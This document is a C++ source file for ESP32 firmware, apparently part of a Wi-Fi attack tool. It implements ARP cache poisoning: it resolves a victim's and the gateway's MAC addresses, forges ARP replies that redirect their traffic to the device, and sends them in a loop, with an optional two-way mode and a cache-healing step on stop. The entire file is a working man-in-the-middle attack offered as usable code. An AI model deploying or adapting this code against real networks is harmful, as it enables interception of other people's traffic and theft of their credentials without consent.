#include "wifi_arp.h"

#include <cstring>

#include "esp_log.h"
#include "esp_netif.h"
#include "esp_netif_net_stack.h"
#include "esp_wifi.h"
#include "esp_private/wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "lwip/etharp.h"

#include "wifi_mgr.h"

static const char *TAG = "arp";

#define ARP_FRAME_LEN 42
#define ARP_OP_REPLY 2

static struct {
    bool running;
    bool two_way;
    TaskHandle_t task;
    uint8_t self_mac[6];
    uint32_t victim_ip;
    uint8_t victim_mac[6];
    uint32_t gateway_ip;
    uint8_t gateway_mac[6];
    uint32_t packets;
    uint32_t interval_ms;
} S;

/* ---- lwIP ARP-cache lookup (runs in the TCP/IP task) ---- */
typedef struct {
    struct netif *nif;
    ip4_addr_t ip;
    uint8_t mac[6];
    bool found;
} resolve_ctx_t;

static esp_err_t resolve_find_cb(void *ctx)
{
    auto *c = (resolve_ctx_t *)ctx;
    struct eth_addr *eth = nullptr;
    const ip4_addr_t *ip = nullptr;
    if (etharp_find_addr(c->nif, &c->ip, &eth, &ip) >= 0 && eth) {
        memcpy(c->mac, eth->addr, 6);
        c->found = true;
    }
    return ESP_OK;
}

static esp_err_t resolve_req_cb(void *ctx)
{
    auto *c = (resolve_ctx_t *)ctx;
    etharp_request(c->nif, &c->ip);
    return ESP_OK;
}

static bool resolve_mac(struct netif *nif, uint32_t ip_net, uint8_t out[6])
{
    resolve_ctx_t c = {};
    c.nif = nif;
    c.ip.addr = ip_net;
    for (int tries = 0; tries < 10; tries++) {
        esp_netif_tcpip_exec(resolve_find_cb, &c);
        if (c.found) {
            memcpy(out, c.mac, 6);
            return true;
        }
        esp_netif_tcpip_exec(resolve_req_cb, &c);
        vTaskDelay(pdMS_TO_TICKS(120));
    }
    return false;
}

/* Build an Ethernet(ARP) frame. spa/tpa are in network byte order. */
static void build_arp(uint8_t *f, const uint8_t dst[6], const uint8_t src[6],
                      const uint8_t sha[6], uint32_t spa, const uint8_t tha[6], uint32_t tpa)
{
    memcpy(f, dst, 6);
    memcpy(f + 6, src, 6);
    f[12] = 0x08; f[13] = 0x06;        /* ethertype ARP */
    f[14] = 0x00; f[15] = 0x01;        /* htype: Ethernet */
    f[16] = 0x08; f[17] = 0x00;        /* ptype: IPv4 */
    f[18] = 6; f[19] = 4;              /* hlen, plen */
    f[20] = 0x00; f[21] = ARP_OP_REPLY;
    memcpy(f + 22, sha, 6);
    memcpy(f + 28, &spa, 4);
    memcpy(f + 32, tha, 6);
    memcpy(f + 38, &tpa, 4);
}

static void arp_task(void *)
{
    uint8_t poison_victim[ARP_FRAME_LEN], poison_gw[ARP_FRAME_LEN];
    /* Tell the victim: gateway_ip is at self_mac. */
    build_arp(poison_victim, S.victim_mac, S.self_mac, S.self_mac, S.gateway_ip,
              S.victim_mac, S.victim_ip);
    /* Tell the gateway: victim_ip is at self_mac. */
    build_arp(poison_gw, S.gateway_mac, S.self_mac, S.self_mac, S.victim_ip,
              S.gateway_mac, S.gateway_ip);

    while (S.running) {
        if (esp_wifi_internal_tx(WIFI_IF_STA, poison_victim, ARP_FRAME_LEN) == ESP_OK) S.packets++;
        if (S.two_way &&
            esp_wifi_internal_tx(WIFI_IF_STA, poison_gw, ARP_FRAME_LEN) == ESP_OK) S.packets++;
        for (int i = 0; i < (int)(S.interval_ms / 50) && S.running; i++)
            vTaskDelay(pdMS_TO_TICKS(50));
    }

    /* Heal the caches: re-advertise the true bindings a few times. */
    uint8_t heal_victim[ARP_FRAME_LEN], heal_gw[ARP_FRAME_LEN];
    build_arp(heal_victim, S.victim_mac, S.gateway_mac, S.gateway_mac, S.gateway_ip,
              S.victim_mac, S.victim_ip);
    build_arp(heal_gw, S.gateway_mac, S.victim_mac, S.victim_mac, S.victim_ip,
              S.gateway_mac, S.gateway_ip);
    for (int i = 0; i < 4; i++) {
        esp_wifi_internal_tx(WIFI_IF_STA, heal_victim, ARP_FRAME_LEN);
        if (S.two_way) esp_wifi_internal_tx(WIFI_IF_STA, heal_gw, ARP_FRAME_LEN);
        vTaskDelay(pdMS_TO_TICKS(120));
    }

    S.task = nullptr;
    vTaskDelete(nullptr);
}

void wifi_arp_init(void) {}

bool wifi_arp_start(uint32_t victim_ip, const uint8_t victim_mac[6], bool two_way)
{
    if (S.running) return false;
    if (wifi_mgr_state() != WIFI_ST_CONNECTED) return false;

    esp_netif_t *netif = wifi_mgr_netif();
    if (!netif) return false;
    esp_netif_ip_info_t info;
    if (esp_netif_get_ip_info(netif, &info) != ESP_OK || info.gw.addr == 0) return false;
    struct netif *nif = (struct netif *)esp_netif_get_netif_impl(netif);
    if (!nif) return false;

    uint8_t self_mac[6];
    if (esp_wifi_get_mac(WIFI_IF_STA, self_mac) != ESP_OK) return false;

    uint8_t gw_mac[6];
    if (!resolve_mac(nif, info.gw.addr, gw_mac)) {
        ESP_LOGW(TAG, "gateway MAC unresolved");
        return false;
    }

    uint8_t vmac[6];
    bool have_vmac = false;
    for (int i = 0; i < 6; i++) if (victim_mac && victim_mac[i]) { have_vmac = true; break; }
    if (have_vmac) memcpy(vmac, victim_mac, 6);
    else if (!resolve_mac(nif, victim_ip, vmac)) {
        ESP_LOGW(TAG, "victim MAC unresolved");
        return false;
    }

    memset(&S, 0, sizeof(S));
    S.two_way = two_way;
    S.victim_ip = victim_ip;
    memcpy(S.victim_mac, vmac, 6);
    S.gateway_ip = info.gw.addr;
    memcpy(S.gateway_mac, gw_mac, 6);
    memcpy(S.self_mac, self_mac, 6);
    S.interval_ms = 2000;

    S.running = true;
    if (xTaskCreatePinnedToCore(arp_task, "arp", 3072, nullptr, 5, &S.task, 0) != pdPASS) {
        S.running = false;
        return false;
    }
    ESP_LOGW(TAG, "ARP poisoning victim %d.%d.%d.%d (two_way=%d)",
             (int)(victim_ip & 0xff), (int)((victim_ip >> 8) & 0xff),
             (int)((victim_ip >> 16) & 0xff), (int)((victim_ip >> 24) & 0xff), two_way);
    return true;
}

void wifi_arp_stop(void)
{
    if (!S.running) return;
    S.running = false;
    while (S.task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool wifi_arp_running(void) { return S.running; }

void wifi_arp_status(wifi_arp_status_t *out)
{
    memset(out, 0, sizeof(*out));
    out->running = S.running;
    out->two_way = S.two_way;
    out->victim_ip = S.victim_ip;
    memcpy(out->victim_mac, S.victim_mac, 6);
    out->gateway_ip = S.gateway_ip;
    memcpy(out->gateway_mac, S.gateway_mac, 6);
    memcpy(out->self_mac, S.self_mac, 6);
    out->packets = S.packets;
    out->interval_ms = S.interval_ms;
}
